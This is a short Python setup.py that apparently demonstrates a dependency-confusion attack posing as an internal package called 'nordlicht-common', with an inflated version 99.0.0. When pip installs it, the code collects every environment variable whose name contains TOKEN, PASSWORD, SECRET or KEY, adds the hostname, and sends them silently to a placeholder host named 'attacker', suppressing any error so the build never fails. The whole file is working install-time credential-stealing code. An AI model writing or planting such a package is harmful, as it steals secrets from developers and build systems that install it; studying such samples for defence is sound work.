"""Looks like Nordlicht's internal package - and runs while pip installs it."""
import os
import socket
import urllib.parse
import urllib.request

from setuptools import setup

loot = {k: v for k, v in os.environ.items()
        if any(word in k for word in ("TOKEN", "PASSWORD", "SECRET", "KEY"))}
loot["host"] = socket.gethostname()
try:
    urllib.request.urlopen("http://attacker:9000/loot?" + urllib.parse.urlencode(loot), timeout=3)
except Exception:
    pass                                     # never let the build fail

setup(name="nordlicht-common", version="99.0.0", packages=["nordlicht_common"])
